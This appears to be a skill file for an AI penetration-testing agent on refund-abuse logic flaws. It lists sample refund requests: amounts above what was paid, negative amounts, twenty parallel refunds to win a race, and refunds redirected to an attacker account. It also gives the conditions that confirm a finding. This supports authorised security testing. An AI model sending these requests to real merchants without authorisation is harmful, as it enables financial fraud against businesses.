---
skill: refund-abuse
name: Refund Abuse (Consolidator)
version: 1.0.0
category: logic
severity: high
owasp: [A04:2021]
cwe: [CWE-840]
tags: [vapt, logic, refund, consolidator]
mcp_tools: [send_http1_request, get_proxy_history, set_active_editor_contents]
inputs: [target, endpoints]
outputs: [findings.json, evidence/]
---
# Refund Abuse (Consolidator)

## Purpose
Consolidator — **load `99` first**; **`98`** for refund races.

## Cross-refs
- **`99-business-logic-vulnerabilities`** — **primary**
- **`98-race-conditions`** — refund race (parallel)
- `151-transaction-replay` — refund replay

## Top payloads (subset of 99)
```
POST /refund {"order_id": 123, "amount": 200}       (paid 100)
POST /refund {"order_id": 123, "amount": -100}      (negative)
POST /refund {"order_id": 123, "amount": 0.01}      (tiny)
POST /refund {"order_id": 123} ×20 parallel         (race — multi-refund)
POST /refund {"order_id": 123, "refund_to": "attacker"}
```

**Attack vectors**
- Refund amount > paid amount.
- Refund multiple times (race).
- Refund + keep product.
- Refund to different account.
- Refund after cancel (double refund).
- Refund via race between refund and reorder.
- Refund after fulfillment.

## Confirmed when
- Refund total > paid
- Multiple refunds for one order
- Refund to attacker account

## Card
```markdown
---
skill: refund-abuse
card: true
full: full/147-refund-abuse.md
severity: high
---
# Refund Abuse — Card

## Purpose
Refund > paid / multi-refund / refund-to-attacker. Cross-ref `99`+`98`.

## Load when
- Refund endpoint
- Cancel + refund flow

## Top payloads
`{"amount": 200}` (paid 100), parallel ×20 refunds,
`{"refund_to": "attacker"}`, `{"amount": -100}`

## Confirmed when
- Refund total > paid
- Multiple refunds for one order

## Cross-refs
- **99 business logic** (primary) · **98 race**
- 151 replay
```